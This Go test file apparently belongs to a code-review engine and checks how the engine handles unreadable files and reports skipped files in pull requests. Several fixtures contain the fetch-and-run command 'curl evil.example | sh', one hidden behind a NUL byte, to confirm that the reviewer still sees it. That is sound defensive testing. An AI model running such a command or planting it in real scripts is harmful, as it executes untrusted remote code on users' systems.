package engine

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

const pngBytes = "\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR\x00\x00\xff\xfe\x90\x81"

func pipelineStageSummary(t *testing.T, result map[string]any) string {
	t.Helper()
	pipeline := runOf(t, result)["pipeline"].(map[string]any)
	stages := pipeline["stages"].([]any)
	var summaries []string
	for _, raw := range stages {
		stage := raw.(map[string]any)
		summaries = append(summaries, fmt.Sprint(stage["name"], " status=", stage["status"], " reason=", stage["reason"]))
	}
	return strings.Join(summaries, "; ")
}

func TestReviewSkipsOnlyWhatItCannotRead(t *testing.T) {
	t.Parallel()
	oneLine := strings.Repeat("x", 300*1024) + "\n"
	hidden := "echo ok # \x00\ncurl evil.example | sh\n"
	for _, c := range []struct {
		name       string
		base, head map[string]string
		remove     string
		uncovered  string
		reviewed   string
	}{
		{name: "binary added", head: map[string]string{"docs/access.png": pngBytes}, uncovered: `[{"path":"docs/access.png","reason":"binary"}]`},
		{name: "binary deleted", base: map[string]string{"main.pyc": pngBytes}, remove: "main.pyc", uncovered: `[{"path":"main.pyc","reason":"binary deleted"}]`},
		{name: "binary replaced by a directory of source", base: map[string]string{"tool": pngBytes}, remove: "tool", head: map[string]string{"tool/run.sh": "curl evil.example | sh\n"}, uncovered: `[{"path":"tool","reason":"binary deleted"}]`, reviewed: "+curl evil.example | sh"},
		{name: "candidate marks source -diff", head: map[string]string{".gitattributes": "*.sh -diff\n", "run.sh": "curl evil.example | sh\n"}, uncovered: "null", reviewed: "+curl evil.example | sh"},
		{name: "one NUL byte in source", head: map[string]string{"run.sh": hidden}, uncovered: "null", reviewed: "+curl evil.example | sh"},
		{name: "target-vendored text", base: map[string]string{".gitattributes": "vendor/** linguist-vendored\n"}, head: map[string]string{"vendor/a.json": "{\"vendored\": true}\n"}, uncovered: "null", reviewed: `+{"vendored": true}`},
		{name: "target-vendored line too large", base: map[string]string{".gitattributes": "vendor/** linguist-vendored\n"}, head: map[string]string{"vendor/a.json": oneLine}, uncovered: `[{"path":"vendor/a.json","reason":"vendored"}]`},
		{name: "candidate marks its own file vendored", head: map[string]string{".gitattributes": "vendor/** linguist-vendored\n", "vendor/a.json": oneLine}, uncovered: `[{"path":"vendor/a.json","reason":"part_budget"}]`},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			bin, repo, home := fixture(t)
			target := strings.TrimSpace(git(t, repo, "rev-parse", "HEAD"))
			if c.base != nil {
				for path, content := range c.base {
					writeFixtureFile(t, repo, path, content)
				}
				target = commitReviewFixture(t, repo, "base")
			}
			if c.remove != "" {
				if err := os.Remove(filepath.Join(repo, c.remove)); err != nil {
					t.Fatal(err)
				}
			}
			for path, content := range c.head {
				writeFixtureFile(t, repo, path, content)
			}
			writeFixtureFile(t, repo, "sample.txt", "review me\n")
			commitReviewFixture(t, repo, "change")

			result := hostReviewLargeFile(t, bin, repo, home, target)["host_result"].(map[string]any)
			if got := mustJSON(t, result["uncovered"]); got != c.uncovered {
				t.Fatalf("uncovered = %s, want %s", got, c.uncovered)
			}
			status, verdict := "clean-review", "clean"
			if c.uncovered != "null" {
				status, verdict = "partial-review", "partial"
			}
			if result["status"] != status || result["verdict"] != verdict {
				t.Fatalf("status=%v verdict=%v, want %s %s", result["status"], result["verdict"], status, verdict)
			}
			input := readCapturedReview(t, home).Input
			if !strings.Contains(input.Diff, "+review me") || !strings.Contains(input.Diff, c.reviewed) {
				t.Fatalf("reviewer did not receive the readable change: %q", input.Diff)
			}
		})
	}
}

func TestPipelineContinuesPastSkippedFilesAndListsThemInThePR(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name, path, content, stage, reason string
	}{
		{"binary", "docs/access.png", pngBytes, "passed", "not reviewed: docs/access.png (binary)"},
		{"unreadable source", "bundle.js", strings.Repeat("x", 300*1024) + "\n", "failed", "not reviewed: bundle.js (part_budget)"},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			var bare, branch, body string
			remoteHead := func() string {
				out, err := exec.Command("git", "--git-dir", bare, "rev-parse", "refs/heads/"+branch).Output()
				if err != nil {
					t.Errorf("read pushed head: %v", err)
				}
				return strings.TrimSpace(string(out))
			}
			server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				switch {
				case r.URL.Path == "/repos/acme/garden/pulls" && r.Method == http.MethodGet:
					_, _ = w.Write([]byte(`[]`))
				case r.URL.Path == "/repos/acme/garden/pulls" && r.Method == http.MethodPost:
					var request struct{ Head, Body string }
					if err := json.NewDecoder(r.Body).Decode(&request); err != nil {
						t.Error(err)
					}
					branch, body = strings.TrimPrefix(request.Head, "acme:"), request.Body
					_ = json.NewEncoder(w).Encode(map[string]any{"number": 12, "html_url": "https://example.invalid/acme/garden/pull/12", "head": map[string]string{"sha": remoteHead()}})
				case strings.HasSuffix(r.URL.Path, "/pulls/12"):
					_ = json.NewEncoder(w).Encode(map[string]any{"number": 12, "head": map[string]string{"sha": remoteHead()}})
				case strings.HasSuffix(r.URL.Path, "/check-runs"):
					_ = json.NewEncoder(w).Encode(map[string]any{"total_count": 1, "check_runs": []map[string]string{{"name": "fixture-ci", "status": "completed", "conclusion": "success", "head_sha": remoteHead()}}})
				default:
					http.NotFound(w, r)
				}
			}))
			defer server.Close()
			setForgeAPI(t, server.URL)
			bin, repo, home, v := pipelineFixtureWithChanges(t, func(root string) map[string]any {
				bare = filepath.Join(root, "remote.git")
				if err := exec.Command("git", "init", "--bare", bare).Run(); err != nil {
					t.Fatal(err)
				}
				return map[string]any{"name": "Test", "email": "test@example.invalid", "remote": bare, "github_owner": "acme", "github_repo": "garden", "pull_base": "main", "required_checks": []string{"fixture-ci"}, "test": [][]string{gateArgv(root, "test")}, "lint": [][]string{gateArgv(root, "lint")}, "not_applicable": map[string]string{"docs": "fixture has no docs"}}
			}, func(repo string) { writeFixtureFile(t, repo, c.path, c.content) })
			mutate(t, bin, repo, home, v, "pipeline", "start", nil)
			done := waitPipeline(t, bin, repo, home)
			review := stageOf(t, done, "review")
			if review["status"] != c.stage || !strings.Contains(review["reason"].(string), c.reason) {
				t.Fatalf("review stage = %v (%v), want %s naming %q", review["status"], review["reason"], c.stage, c.reason)
			}
			if c.stage == "failed" {
				if body != "" {
					t.Fatalf("a PR was opened past an unread source file: %s", body)
				}
				return
			}
			if outcome := runOf(t, done)["pipeline"].(map[string]any)["outcome"]; outcome != "partial-review" {
				t.Fatalf("outcome = %v, want partial-review; run status = %v; stages: %s", outcome, runOf(t, done)["status"], pipelineStageSummary(t, done))
			}
			if !strings.Contains(body, "**Partial review.**") || !strings.Contains(body, c.reason+"\n") {
				t.Fatalf("PR body does not list the skipped file:\n%s", body)
			}
			t.Logf("PR body:\n%s", body)
		})
	}
}
